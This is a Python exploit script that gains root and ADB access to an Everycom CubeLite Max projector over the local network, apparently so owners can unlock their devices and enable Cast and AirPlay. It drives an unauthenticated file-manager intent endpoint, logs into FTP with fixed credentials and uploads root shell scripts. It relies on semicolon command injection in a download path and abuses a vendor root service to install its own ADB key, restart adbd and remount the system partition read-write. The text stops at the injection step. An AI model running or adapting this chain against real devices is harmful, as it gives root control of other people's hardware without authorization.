#!/usr/bin/env python3
"""One-shot ADB authorization for Everycom CubeLite Max (Hi3751V560).

Chain:
  1. xbfile push daemon /wx_intent (TCP 58888) starts the non-exported
     FTPServerService and DownloadService inside com.xiaobaifile.tv.kls.
  2. A download target path containing ';' turns xbfile's
     `sh -c "chmod 775 <path>"` into command execution as the xbfile UID.
  3. The vendor root service /system/bin/runshell is driven through
     vendor.zvt.patch_zvt_config_sh / vendor.zvt.runshell_config_flag.
     It writes this computer's ADB public key to /data/misc/adb/adb_keys,
     fixes owner/mode/SELinux label and restarts adbd.
  4. The minimal com.android.systemui ADB approval dialog bundled next to
     this script is installed over ADB, so future computers can authorize
     themselves from the projector screen without running this script.
  5. If Chromecast built-in (com.google.android.apps.mediashell) is present
     but not privileged, it is registered in system_ext with its privileged
     permission allowlist so the Cast receiver stops crashing on Android 12.
     If Google Cast is already running, this step is skipped without changes.
  6. If WhalePlay is blocked from starting AirPlay by the vendor's forced
     upgrade check, the official signed WhalePlay update is installed,
     verified against its SHA-256 and activated with a reboot.

Requires Python 3 (stdlib only) and, for verification/usage, Android platform-tools.
"""

import argparse
import ftplib
import hashlib
import io
import json
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

XBFILE_PACKAGE = "com.xiaobaifile.tv.kls"
WX_PORT = 58888
FTP_PORT = 2121
ADB_PORT = 5555
DEFAULT_HOST = "192.168.50.85"
CONSENT_APK = "systemui-adb-consent.apk"
MEDIASHELL_PACKAGE = "com.google.android.apps.mediashell"
CAST_HTTP_PORT = 8008
CAST_V2_PORT = 8009
WHALEPLAY_PACKAGE = "com.zeasn.tv.cast"
WHALEPLAY_SERVICE = (
    "com.zeasn.tv.cast/com.changhong.mmp.airplay.service.MyAirPlayInitService"
)
WHALEPLAY_MIN_VERSION_CODE = 1051300
WHALEPLAY_VERSION = "1.5.13"
WHALEPLAY_APK_URL = (
    "https://cache.zeasn.tv/prod/asp-mgr-api/asp/apk/com.zeasn.tv.cast/"
    "signed7/202612040143401796348620771.apk"
)
WHALEPLAY_APK_SHA256 = (
    "3ff024007d0b210e9b01bb90c178c4c98cac27135cd7d9209c62695c9dd7f84c"
)
AIRPLAY_PORTS = (7000, 7001, 7100)

ROOT_SH = r"""#!/system/bin/sh
exec > /data/local/tmp/rootlog 2>&1
echo "root_start $(date)"
id
cp /storage/emulated/0/k /data/local/tmp/k
chmod 644 /data/local/tmp/k
cp /data/local/tmp/k /data/misc/adb/adb_keys
chmod 640 /data/misc/adb/adb_keys
chown system:shell /data/misc/adb/adb_keys
restorecon /data/misc/adb/adb_keys 2>/dev/null
ls -lZ /data/misc/adb/adb_keys
wc -c /data/misc/adb/adb_keys
kill -9 $(pidof adbd)
sleep 1
echo "adbd=$(getprop init.svc.adbd)"
echo ROOT_RESULT=OK
chmod 644 /data/local/tmp/rootlog
"""

UNLOCK_SH = r"""#!/system/bin/sh
LOG=/storage/emulated/0/cubelite_unlock.log
exec > "$LOG" 2>&1
echo "start $(date)"
id
echo "runshell=$(getprop init.svc.runshell)"
setprop vendor.zvt.runshell_config_flag 0
setprop vendor.zvt.patch_zvt_config_sh ''
sleep 0.3
setprop vendor.zvt.patch_zvt_config_sh 'sh /storage/emulated/0/root.sh'
echo "setcmd_rc=$?"
setprop vendor.zvt.runshell_config_flag 1
echo "setflag_rc=$?"
i=0
while [ "$(getprop vendor.zvt.runshell_config_flag)" = "1" ] && [ "$i" -lt 50 ]; do
    sleep 0.2
    i=$((i + 1))
done
echo "flag_after=$(getprop vendor.zvt.runshell_config_flag)"
i=0
while [ "$i" -lt 30 ]; do
    if grep -q 'ROOT_RESULT=' /data/local/tmp/rootlog 2>/dev/null; then
        break
    fi
    sleep 0.2
    i=$((i + 1))
done
sleep 0.5
echo "---rootlog---"
cat /data/local/tmp/rootlog 2>&1
echo "---end-rootlog---"
if grep -q 'ROOT_RESULT=OK' /data/local/tmp/rootlog 2>/dev/null; then
    echo "RESULT=OK"
else
    echo "RESULT=ERR"
fi
setprop vendor.zvt.patch_zvt_config_sh ''
setprop vendor.zvt.runshell_config_flag 0
exit 0
"""


CAST_SETUP_SH = r"""#!/system/bin/sh
LOG=/data/local/tmp/cubelite_cast_setup.log
exec > "$LOG" 2>&1
trap 'chmod 644 "$LOG" 2>/dev/null' 0
set -x
SRC="$(/system/bin/pm path com.google.android.apps.mediashell 2>/dev/null | head -n 1)"
SRC="${SRC#package:}"
if [ ! -f "$SRC" ]; then
    echo "CAST_SETUP_ERR=no_base_apk"
    exit 20
fi
DIR="${SRC%/*}"
if [ ! -d "$DIR/lib" ]; then
    echo "CAST_SETUP_ERR=no_native_libs"
    exit 21
fi
mkdir -p /data/misc/mediashell-priv || { echo "CAST_SETUP_ERR=mkdir_priv"; exit 22; }
cp "$SRC" /data/misc/mediashell-priv/mediashell-base.apk || { echo "CAST_SETUP_ERR=copy_apk"; exit 23; }
rm -rf /data/misc/mediashell-priv/lib
cp -a "$DIR/lib" /data/misc/mediashell-priv/lib || { echo "CAST_SETUP_ERR=copy_lib"; exit 24; }
chown -R root:root /data/misc/mediashell-priv || { echo "CAST_SETUP_ERR=chown_priv"; exit 25; }
chmod 755 /data/misc/mediashell-priv
chmod 644 /data/misc/mediashell-priv/mediashell-base.apk
chmod -R a+rX /data/misc/mediashell-priv/lib
if ! mount -o remount,rw /; then
    echo "CAST_SETUP_ERR=remount_rw"
    exit 26
fi
mkdir -p /system/system_ext/priv-app/MediaShell || { mount -o remount,ro / 2>/dev/null; echo "CAST_SETUP_ERR=mkdir_system"; exit 27; }
chmod 755 /system/system_ext/priv-app/MediaShell
ln -sfn /data/misc/mediashell-priv/mediashell-base.apk /system/system_ext/priv-app/MediaShell/MediaShell.apk || { mount -o remount,ro / 2>/dev/null; echo "CAST_SETUP_ERR=symlink_apk"; exit 28; }
ln -sfn /data/misc/mediashell-priv/lib /system/system_ext/priv-app/MediaShell/lib || { mount -o remount,ro / 2>/dev/null; echo "CAST_SETUP_ERR=symlink_lib"; exit 29; }
cp /data/local/tmp/cubelite_cast_allowlist.xml /system/etc/permissions/privapp-permissions-mediashell.xml || { mount -o remount,ro / 2>/dev/null; echo "CAST_SETUP_ERR=copy_allowlist"; exit 30; }
chown root:root /system/etc/permissions/privapp-permissions-mediashell.xml
chmod 644 /system/etc/permissions/privapp-permissions-mediashell.xml
restorecon -R /system/system_ext/priv-app/MediaShell /system/etc/permissions/privapp-permissions-mediashell.xml 2>/dev/null
sync
mount -o remount,ro / 2>/dev/null || true
echo "CAST_SETUP_OK"
"""

CAST_ALLOWLIST_SH = r"""#!/system/bin/sh
LOG=/data/local/tmp/cubelite_cast_setup.log
exec > "$LOG" 2>&1
trap 'chmod 644 "$LOG" 2>/dev/null' 0
set -x
if ! mount -o remount,rw /; then
    echo "CAST_ALLOWLIST_ERR=remount_rw"
    exit 40
fi
cp /data/local/tmp/cubelite_cast_allowlist.xml /system/etc/permissions/privapp-permissions-mediashell.xml || { mount -o remount,ro / 2>/dev/null; echo "CAST_ALLOWLIST_ERR=copy_allowlist"; exit 41; }
chown root:root /system/etc/permissions/privapp-permissions-mediashell.xml
chmod 644 /system/etc/permissions/privapp-permissions-mediashell.xml
restorecon /system/etc/permissions/privapp-permissions-mediashell.xml 2>/dev/null
sync
mount -o remount,ro / 2>/dev/null || true
echo "CAST_ALLOWLIST_OK"
"""


def log(msg):
    print(msg, flush=True)


def tcp_open(host, port, timeout=0.5):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        return s.connect_ex((host, port)) == 0
    finally:
        s.close()


def wait_tcp(host, port, timeout):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if tcp_open(host, port):
            return True
        time.sleep(0.25)
    return False


def find_adb(arg):
    if arg:
        return arg
    found = shutil.which("adb")
    if found:
        return found
    candidates = [
        Path.home() / "Android/Sdk/platform-tools/adb",
        Path.home() / "Library/Android/sdk/platform-tools/adb",
        Path("/usr/bin/adb"),
        Path("/usr/local/bin/adb"),
        Path("/opt/android-sdk/platform-tools/adb"),
    ]
    for c in candidates:
        if c.exists():
            return str(c)
    return None


def local_ip_for(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((host, port))
        return s.getsockname()[0]
    finally:
        s.close()


class WxClient:
    def __init__(self, host, port, timeout):
        self.url = f"http://{host}:{port}/wx_intent"
        self.timeout = timeout
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def send(self, pack, act=None, action="android.intent.action.MAIN",
             values=None, flag=0, is_service=False, is_broadcast=False):
        data = {
            "pack": pack,
            "act": act or "",
            "action": action,
            "flag": flag,
            "isService": is_service,
            "isBroadcast": is_broadcast,
            "packName": "",
            "packUrl": "",
            "data": "",
            "type": "",
            "version": 1,
            "values": values or [],
        }
        req = urllib.request.Request(
            self.url,
            data=json.dumps(data).encode(),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with self.opener.open(req, timeout=self.timeout) as r:
            body = r.read().decode("utf-8", "replace")
            if r.status != 200:
                raise RuntimeError(f"wx_intent HTTP {r.status}: {body}")
            return body


def svc_int(name, value):
    return {"type": 0, "name": name, "value": str(value)}


def svc_str(name, value):
    return {"type": 1, "name": name, "value": value}


class DownloadHTTPState:
    def __init__(self):
        self.event = threading.Event()
        self.requests = []


def start_http_server(bind_port, state):
    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *args):
            pass

        def do_GET(self):
            state.requests.append(self.path)
            state.event.set()
            body = b"cubelite-adb-unlock\n"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_HEAD(self):
            state.event.set()
            self.send_response(200)
            self.send_header("Content-Length", "0")
            self.end_headers()

    srv = ThreadingHTTPServer(("0.0.0.0", bind_port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def ftp_connect(host, port, timeout):
    ftp = ftplib.FTP()
    ftp.connect(host, port, timeout=timeout)
    ftp.login("admin", "x")
    return ftp


def ftp_fetch(host, port, remote_path, timeout=5):
    ftp = ftp_connect(host, port, timeout)
    try:
        buf = io.BytesIO()
        ftp.retrbinary(f"RETR {remote_path}", buf.write)
        return buf.getvalue()
    finally:
        try:
            ftp.quit()
        except Exception:
            ftp.close()


def ftp_delete_quiet(host, port, remote_path):
    try:
        ftp = ftp_connect(host, port, 4)
        try:
            ftp.delete(remote_path)
        finally:
            ftp.quit()
    except Exception:
        pass


def ensure_default_key(key_path, adb):
    if key_path.exists():
        return
    default = Path.home() / ".android" / "adbkey.pub"
    if key_path != default or not adb:
        raise SystemExit(
            f"ADB public key not found: {key_path}\n"
            "Run `adb keygen ~/.android/adbkey` or pass --key PATH."
        )
    private_path = key_path.with_suffix("")
    if private_path.exists():
        raise SystemExit(
            f"{private_path} exists but {key_path} is missing; regenerate the ADB key first."
        )
    key_path.parent.mkdir(parents=True, exist_ok=True)
    log(f"[*] ADB key not found, generating {private_path} with adb keygen...")
    subprocess.run([adb, "keygen", str(private_path)], check=True)
    if not key_path.exists():
        raise SystemExit(f"adb keygen did not create {key_path}")


def verify_adb(adb, host, port, timeout=15):
    deadline = time.time() + timeout
    serial = f"{host}:{port}"
    device_re = re.compile(rf"^{re.escape(serial)}\s+device\b", re.M)

    while time.time() < deadline:
        if not tcp_open(host, port, 0.5):
            time.sleep(0.5)
            continue
        subprocess.run([adb, "disconnect", serial], capture_output=True,
                       text=True, timeout=10)
        conn = subprocess.run([adb, "connect", serial], capture_output=True,
                              text=True, timeout=10)
        time.sleep(0.7)
        devices = subprocess.run([adb, "devices", "-l"], capture_output=True,
                                 text=True, timeout=10)
        if device_re.search(devices.stdout):
            shell = subprocess.run(
                [adb, "-s", serial, "shell", "id"],
                capture_output=True, text=True, timeout=10,
            )
            if shell.returncode == 0 and "uid=" in shell.stdout:
                log("[+] ADB VERIFIED:")
                log("    " + conn.stdout.strip().replace("\n", "\n    "))
                log("    " + devices.stdout.strip().replace("\n", "\n    "))
                log("    " + shell.stdout.strip().replace("\n", "\n    "))
                return True
        time.sleep(1.0)
    return False


def install_apk(adb, serial, apk_path, timeout=120, label="APK"):
    res = subprocess.run(
        [adb, "-s", serial, "install", "-r", str(apk_path)],
        capture_output=True, text=True, timeout=timeout,
    )
    out = "\n".join(
        part.strip() for part in (res.stdout, res.stderr) if part and part.strip()
    )
    if res.returncode != 0 or "Success" not in out:
        if out:
            log(out)
        raise SystemExit(f"failed to install {label} on {serial}")


def install_consent_ui(adb, host, port, apk_path, timeout=60):
    serial = f"{host}:{port}"
    log(f"[*] installing ADB consent UI: {apk_path.name}")
    install_apk(adb, serial, apk_path, timeout=timeout, label="ADB consent UI APK")

    pkg = subprocess.run(
        [adb, "-s", serial, "shell", "dumpsys", "package", "com.android.systemui"],
        capture_output=True, text=True, timeout=15,
    )
    if "com.android.systemui" not in pkg.stdout:
        raise SystemExit(
            "ADB consent UI APK installed but package com.android.systemui was not found"
        )
    m = re.search(r"versionName=(\S+)", pkg.stdout)
    version = m.group(1) if m else "unknown"
    log(f"[+] ADB consent UI ready: com.android.systemui {version}")


def adb_shell(adb, serial, command, timeout=15):
    return subprocess.run(
        [adb, "-s", serial, "shell", command],
        capture_output=True, text=True, timeout=timeout,
    )


def package_state(adb, serial, package):
    res = adb_shell(adb, serial, f"dumpsys package {package}", timeout=20)
    out = res.stdout
    if res.returncode != 0 or "codePath=" not in out:
        return None
    priv_m = re.search(r"privateFlags=\[([^\]]*)\]", out)
    flags_m = re.search(r"pkgFlags=\[([^\]]*)\]", out)
    stopped_m = re.search(r"User 0:[^\n]*stopped=(true|false)", out)
    code_paths = re.findall(r"^\s*codePath=(\S+)", out, re.M)
    version_m = re.search(r"versionCode=(\d+)", out)
    name_m = re.search(r"versionName=(\S+)", out)
    return {
        "version_code": int(version_m.group(1)) if version_m else 0,
        "version_name": name_m.group(1) if name_m else "?",
        "privileged": "PRIVILEGED" in (priv_m.group(1) if priv_m else ""),
        "system_flag": "SYSTEM" in (flags_m.group(1) if flags_m else ""),
        "system_path": any(
            p.startswith(("/system/", "/product/", "/vendor/", "/system_ext/"))
            for p in code_paths
        ),
        "modify_audio_routing": bool(
            re.search(r"android\.permission\.MODIFY_AUDIO_ROUTING:\s*granted=true", out)
        ),
        "stopped": bool(stopped_m and stopped_m.group(1) == "true"),
        "code_paths": code_paths,
    }


def build_cast_allowlist(adb, serial):
    pkg = adb_shell(adb, serial, f"dumpsys package {MEDIASHELL_PACKAGE}", timeout=20)
    requested = []
    in_req = False
    for line in pkg.stdout.splitlines():
        if re.match(r"^\s*requested permissions:\s*$", line):
            in_req = True
            continue
        if in_req:
            if re.match(r"^\s*(install|runtime) permissions:\s*$", line):
                break
            m = re.match(r"^\s+(\S+)\s*$", line)
            if m:
                requested.append(m.group(1))
            elif not line.strip():
                break

    perms_res = adb_shell(adb, serial, "pm list permissions -f", timeout=30)
    protection = {}
    current = None
    for line in perms_res.stdout.splitlines():
        m = re.search(r"\+ permission:(\S+)", line)
        if m:
            current = m.group(1)
            continue
        m = re.search(r"protectionLevel:(\S+)", line)
        if m and current:
            protection[current] = m.group(1)
            current = None

    allowed = sorted(
        p for p in requested
        if p.startswith("android.permission.") and "privileged" in protection.get(p, "")
    )
    if (
        "android.permission.MODIFY_AUDIO_ROUTING" in requested
        and "android.permission.MODIFY_AUDIO_ROUTING" not in allowed
    ):
        allowed.append("android.permission.MODIFY_AUDIO_ROUTING")
        allowed.sort()
    if not allowed:
        raise SystemExit(
            "could not determine privileged permissions for Chromecast built-in"
        )
    lines = [
        '<?xml version="1.0" encoding="utf-8"?>',
        "<permissions>",
        f'    <privapp-permissions package="{MEDIASHELL_PACKAGE}">',
    ]
    lines.extend(f'        <permission name="{p}"/>' for p in allowed)
    lines.extend([
        "    </privapp-permissions>",
        "</permissions>",
        "",
    ])
    return "\n".join(lines), allowed


def run_root_script(adb, serial, script_text, allowlist_xml, marker, timeout=180):
    with tempfile.TemporaryDirectory(prefix="cubelite_cast_") as td:
        script_path = Path(td) / "cast_setup.sh"
        xml_path = Path(td) / "allowlist.xml"
        script_path.write_text(script_text, encoding="utf-8")
        xml_path.write_text(allowlist_xml, encoding="utf-8")
        for local_path, remote_path in (
            (script_path, "/data/local/tmp/cubelite_cast_setup.sh"),
            (xml_path, "/data/local/tmp/cubelite_cast_allowlist.xml"),
        ):
            r = subprocess.run(
                [adb, "-s", serial, "push", str(local_path), remote_path],
                capture_output=True, text=True, timeout=30,
            )
            if r.returncode != 0:
                raise SystemExit(
                    f"failed to push {remote_path}: {r.stderr.strip() or r.stdout.strip()}"
                )

    trigger = (
        "chmod 644 /data/local/tmp/cubelite_cast_setup.sh "
        "/data/local/tmp/cubelite_cast_allowlist.xml && "
        "setprop vendor.zvt.patch_zvt_config_sh 'sh /data/local/tmp/cubelite_cast_setup.sh' && "
        "setprop vendor.zvt.runshell_config_flag 0 && "
        "setprop vendor.zvt.runshell_config_flag 1"
    )
    r = adb_shell(adb, serial, trigger, timeout=20)
    if r.returncode != 0:
        raise SystemExit(
            f"failed to trigger Google Cast root setup: {r.stderr.strip() or r.stdout.strip()}"
        )

    deadline = time.time() + timeout
    log_text = ""
    ok = False
    try:
        while time.time() < deadline:
            r = adb_shell(
                adb, serial,
                "cat /data/local/tmp/cubelite_cast_setup.log 2>/dev/null",
                timeout=10,
            )
            log_text = r.stdout if r.returncode == 0 else ""
            if marker in log_text:
                ok = True
                break
            if "CAST_SETUP_ERR=" in log_text or "CAST_ALLOWLIST_ERR=" in log_text:
                break
            time.sleep(1.0)
    finally:
        adb_shell(
            adb, serial,
            "rm -f /data/local/tmp/cubelite_cast_setup.sh "
            "/data/local/tmp/cubelite_cast_allowlist.xml "
            "/data/local/tmp/cubelite_cast_setup.log",
            timeout=10,
        )
    if not ok:
        tail = "\n".join(log_text.strip().splitlines()[-25:])
        raise SystemExit(
            f"Google Cast root setup failed (marker {marker} not found):\n{tail}"
        )


def wait_cast_ports(host, timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if tcp_open(host, CAST_HTTP_PORT, 0.7) and tcp_open(host, CAST_V2_PORT, 0.7):
            return True
        time.sleep(0.5)
    return False


def reboot_and_wait(adb, host, port, timeout=180, reason="Google Cast"):
    serial = f"{host}:{port}"
    log(f"[*] rebooting projector to activate {reason}...")
    try:
        subprocess.run(
            [adb, "-s", serial, "reboot"],
            capture_output=True, text=True, timeout=15,
        )
    except subprocess.TimeoutExpired:
        pass
    time.sleep(3)
    deadline = time.time() + timeout
    attempt = 0
    while time.time() < deadline:
        attempt += 1
        try:
            if attempt % 3 == 0:
                subprocess.run(
                    [adb, "disconnect", serial],
                    capture_output=True, text=True, timeout=8,
                )
            subprocess.run(
                [adb, "connect", serial],
                capture_output=True, text=True, timeout=10,
            )
            devices = subprocess.run(
                [adb, "devices"], capture_output=True, text=True, timeout=10,
            ).stdout
            if re.search(rf"^{re.escape(serial)}\s+device\b", devices, re.M):
                boot = subprocess.run(
                    [adb, "-s", serial, "shell", "getprop", "sys.boot_completed"],
                    capture_output=True, text=True, timeout=10,
                )
                if boot.returncode == 0 and boot.stdout.strip() == "1":
                    log("[+] projector rebooted and ADB is back")
                    return True
        except subprocess.TimeoutExpired:
            pass
        time.sleep(2.0)
    return False


def kickstart_mediashell(adb, serial):
    adb_shell(adb, serial, f"pm enable --user 0 {MEDIASHELL_PACKAGE}", timeout=15)
    adb_shell(
        adb, serial,
        "am start -n com.google.android.apps.mediashell/.settings.CastSettingsActivity",
        timeout=15,
    )
    time.sleep(1.0)
    adb_shell(adb, serial, "input keyevent KEYCODE_HOME", timeout=10)


def enable_google_cast(adb, host, port, timeout=180):
    serial = f"{host}:{port}"
    log("[*] checking Google Cast (Chromecast built-in)...")
    info = package_state(adb, serial, MEDIASHELL_PACKAGE)
    if info is None:
        log(f"[!] {MEDIASHELL_PACKAGE} is not installed; skipping Google Cast setup")
        return False
    if tcp_open(host, CAST_HTTP_PORT, 0.7) and tcp_open(host, CAST_V2_PORT, 0.7):
        log(
            f"[+] Google Cast already enabled (ports {CAST_HTTP_PORT}/{CAST_V2_PORT} open); skipping"
        )
        return True

    if info["privileged"] and info["modify_audio_routing"]:
        log("[*] Google Cast package is privileged; waiting for receiver ports...")
        if wait_cast_ports(host, timeout=20):
            log("[+] Google Cast already enabled; skipping")
            return True
        kickstart_mediashell(adb, serial)
        if not reboot_and_wait(adb, host, port, timeout=timeout):
            raise SystemExit("projector did not return after Google Cast reboot")
        if wait_cast_ports(host, timeout=30):
            log("[+] Google Cast enabled")
            return True
        log(
            f"[!] Google Cast receiver did not open ports {CAST_HTTP_PORT}/{CAST_V2_PORT}"
        )
        return False

    allowlist_xml, allowed = build_cast_allowlist(adb, serial)
    log(f"[*] Google Cast privileged allowlist: {len(allowed)} permissions")

    if info["privileged"]:
        log("[*] Google Cast is privileged but MODIFY_AUDIO_ROUTING is missing; adding allowlist...")
        run_root_script(
            adb, serial, CAST_ALLOWLIST_SH, allowlist_xml,
            "CAST_ALLOWLIST_OK", timeout=60,
        )
        kickstart_mediashell(adb, serial)
        if not reboot_and_wait(adb, host, port, timeout=timeout):
            raise SystemExit("projector did not return after Google Cast allowlist reboot")
        info = package_state(adb, serial, MEDIASHELL_PACKAGE)
        if not info or not info["privileged"] or not info["modify_audio_routing"]:
            raise SystemExit(
                "Google Cast allowlist was installed but privileged permissions did not apply after reboot"
            )
        if not wait_cast_ports(host, timeout=30):
            log(
                f"[!] Google Cast receiver did not open ports {CAST_HTTP_PORT}/{CAST_V2_PORT}"
            )
            return False
        log(f"[+] Google Cast enabled: ports {CAST_HTTP_PORT}/{CAST_V2_PORT} are open")
        return True

    own_path = any(
        p.startswith("/system/system_ext/priv-app/MediaShell")
        for p in info["code_paths"]
    )
    if (info["system_flag"] or info["system_path"]) and not own_path:
        log(
            f"[!] {MEDIASHELL_PACKAGE} is already a system package but not privileged; "
            "skipping Google Cast setup to avoid conflicts"
        )
        return False

    log(
        f"[*] enabling Google Cast: installing {MEDIASHELL_PACKAGE} as privileged system_ext app..."
    )
    run_root_script(
        adb, serial, CAST_SETUP_SH, allowlist_xml,
        "CAST_SETUP_OK", timeout=timeout,
    )
    kickstart_mediashell(adb, serial)
    if not reboot_and_wait(adb, host, port, timeout=timeout):
        raise SystemExit("projector did not return after reboot to activate Google Cast")
    info = package_state(adb, serial, MEDIASHELL_PACKAGE)
    if not info or not info["privileged"] or not info["modify_audio_routing"]:
        raise SystemExit(
            "Google Cast package did not become privileged after reboot"
        )
    if not wait_cast_ports(host, timeout=30):
        log(
            f"[!] Google Cast package is privileged but ports {CAST_HTTP_PORT}/{CAST_V2_PORT} are not listening"
        )
        return False
    log(
        f"[+] Google Cast enabled: {MEDIASHELL_PACKAGE} is privileged and ports "
        f"{CAST_HTTP_PORT}/{CAST_V2_PORT} are open"
    )
    return True


def download_verified_apk(url, dest, sha256_hex, timeout=120):
    log(f"[*] downloading official WhalePlay {WHALEPLAY_VERSION} APK...")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(url, timeout=timeout) as response, dest.open("wb") as out:
            shutil.copyfileobj(response, out)
    except OSError as exc:
        raise SystemExit(f"failed to download WhalePlay APK: {exc}") from exc
    digest = hashlib.sha256()
    with dest.open("rb") as src:
        for chunk in iter(lambda: src.read(1024 * 1024), b""):
            digest.update(chunk)
    if digest.hexdigest() != sha256_hex:
        raise SystemExit(
            f"WhalePlay APK SHA-256 mismatch: {digest.hexdigest()} != {sha256_hex}"
        )
    log(
        f"[+] WhalePlay APK downloaded and SHA-256 verified "
        f"({dest.stat().st_size} bytes)"
    )
    return dest


def wait_airplay_ports(host, timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if all(tcp_open(host, port, 0.7) for port in AIRPLAY_PORTS):
            return True
        time.sleep(0.5)
    return False


def kickstart_airplay(adb, serial):
    adb_shell(adb, serial, f"am startservice -n {WHALEPLAY_SERVICE}", timeout=15)
    time.sleep(1.0)


def install_whaleplay_update(adb, host, port, timeout=180):
    serial = f"{host}:{port}"
    log(
        "[*] WhalePlay is blocked by the vendor forced upgrade; "
        f"installing official {WHALEPLAY_VERSION}..."
    )
    with tempfile.TemporaryDirectory(prefix="cubelite_whaleplay_") as td:
        apk = download_verified_apk(
            WHALEPLAY_APK_URL, Path(td) / "whaleplay.apk", WHALEPLAY_APK_SHA256
        )
        install_apk(adb, serial, apk, timeout=max(timeout, 180), label="WhalePlay APK")
    if not reboot_and_wait(
        adb, host, port, timeout=max(timeout, 240),
        reason="AirPlay (WhalePlay update)",
    ):
        raise SystemExit("projector did not return after AirPlay update reboot")
    info = package_state(adb, serial, WHALEPLAY_PACKAGE)
    if not info or info["version_code"] < WHALEPLAY_MIN_VERSION_CODE:
        raise SystemExit("WhalePlay update did not become active after reboot")
    return info


def enable_airplay(adb, host, port, timeout=180):
    serial = f"{host}:{port}"
    log("[*] checking AirPlay (WhalePlay)...")
    if wait_airplay_ports(host, 1):
        log("[+] AirPlay already enabled (ports 7000/7001/7100 open); skipping")
        return True
    info = package_state(adb, serial, WHALEPLAY_PACKAGE)
    if info is None:
        log(f"[!] {WHALEPLAY_PACKAGE} is not installed; skipping AirPlay setup")
        return False
    updated = info["version_code"] < WHALEPLAY_MIN_VERSION_CODE
    if updated:
        info = install_whaleplay_update(adb, host, port, timeout)
    else:
        log(
            f"[*] WhalePlay {info['version_name']} is installed; "
            "restarting AirPlay service..."
        )
        kickstart_airplay(adb, serial)
    if not wait_airplay_ports(host, 30):
        if updated:
            kickstart_airplay(adb, serial)
        if not wait_airplay_ports(host, 20):
            raise SystemExit(
                "WhalePlay is installed but AirPlay ports 7000/7001/7100 did not open"
            )
    log(
        f"[+] AirPlay enabled: WhalePlay {info['version_name']}, "
        "ports 7000/7001/7100 open"
    )
    return True


def main():
    ap = argparse.ArgumentParser(
        description="Разблокировать ADB на Everycom CubeLite Max (Hi3751V560) по сети."
    )
    ap.add_argument("--host", default=DEFAULT_HOST, help="IP проектора (по умолчанию 192.168.50.85)")
    ap.add_argument("--wx-port", type=int, default=WX_PORT, help="порт /wx_intent (58888)")
    ap.add_argument("--ftp-port", type=int, default=FTP_PORT, help="порт SwiFTP (2121)")
    ap.add_argument("--adb-port", type=int, default=ADB_PORT, help="порт adbd (5555)")
    ap.add_argument("--key", default=str(Path.home() / ".android" / "adbkey.pub"),
                    help="ADB public key компьютера (по умолчанию ~/.android/adbkey.pub)")
    ap.add_argument("--local-ip", default=None,
                    help="IP этого компьютера, доступный проектору (определяется автоматически)")
    ap.add_argument("--http-port", type=int, default=0,
                    help="локальный порт HTTP для DownloadService (0 = случайный свободный)")
    ap.add_argument("--adb", default=None, help="путь к adb (по умолчанию ищется в PATH/SDK)")
    ap.add_argument("--consent-apk",
                    default=str(Path(__file__).resolve().parent / CONSENT_APK),
                    help="APK окна подтверждения ADB (по умолчанию рядом со скриптом)")
    ap.add_argument("--timeout", type=float, default=10.0, help="таймаут сетевых шагов, сек")
    args = ap.parse_args()

    host = args.host
    adb = find_adb(args.adb)
    key_path = Path(args.key).expanduser()
    consent_apk = Path(args.consent_apk).expanduser()
    if not consent_apk.is_file():
        raise SystemExit(
            f"ADB consent UI APK not found: {consent_apk}\n"
            f"Keep {CONSENT_APK} next to {Path(__file__).name} or pass --consent-apk PATH."
        )
    ensure_default_key(key_path, adb)
    key_bytes = key_path.read_bytes()
    if not key_bytes.strip():
        raise SystemExit(f"empty ADB public key: {key_path}")
    if not key_bytes.endswith(b"\n"):
        key_bytes += b"\n"
    log(f"[*] target={host}, key={key_path} ({len(key_bytes)} bytes)")

    if not tcp_open(host, args.wx_port):
        log(f"[*] waiting for xbfile /wx_intent on {host}:{args.wx_port} (up to 30s)...")
        if not wait_tcp(host, args.wx_port, timeout=max(args.timeout, 30.0)):
            raise SystemExit(
                f"/wx_intent port {args.wx_port} is closed on {host}. "
                "Is the projector powered on, booted and on the same network?"
            )

    wx = WxClient(host, args.wx_port, args.timeout)

    # 1. Start xbfile FTP service if it is not already listening.
    if not tcp_open(host, args.ftp_port):
        log("[*] starting xbfile FTPServerService via /wx_intent...")
        wx.send(XBFILE_PACKAGE,
                "com.xiaobaifile.tv.business.ftp.FTPServerService",
                is_service=True)
        if not wait_tcp(host, args.ftp_port, timeout=args.timeout):
            raise SystemExit(f"FTP port {args.ftp_port} did not open")
    else:
        log("[*] xbfile FTP already running")

    local_ip = args.local_ip or local_ip_for(host, args.wx_port)
    http_state = DownloadHTTPState()
    httpd = start_http_server(args.http_port, http_state)
    http_port = httpd.server_address[1]
    probe_url = f"http://{local_ip}:{http_port}/probe.apk"
    log(f"[*] local HTTP: {probe_url}")

    try:
        # 2. Upload key and payloads over xbfile FTP.
        log("[*] uploading ADB key and scripts via FTP...")
        ftp = ftp_connect(host, args.ftp_port, args.timeout)
        try:
            for d in (
                "/Android",
                "/Android/data",
                "/Android/data/com.xiaobaifile.tv.kls",
                "/Android/data/com.xiaobaifile.tv.kls/cache",
            ):
                try:
                    ftp.mkd(d)
                except ftplib.Error:
                    pass

            try:
                ftp.delete("/cubelite_unlock.log")
            except ftplib.Error:
                pass

            ftp.storbinary("STOR /k", io.BytesIO(key_bytes))
            ftp.storbinary("STOR /root.sh", io.BytesIO(ROOT_SH.encode()))
            ftp.storbinary("STOR /unlock.sh", io.BytesIO(UNLOCK_SH.encode()))
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

        # 3. DownloadService path injection:
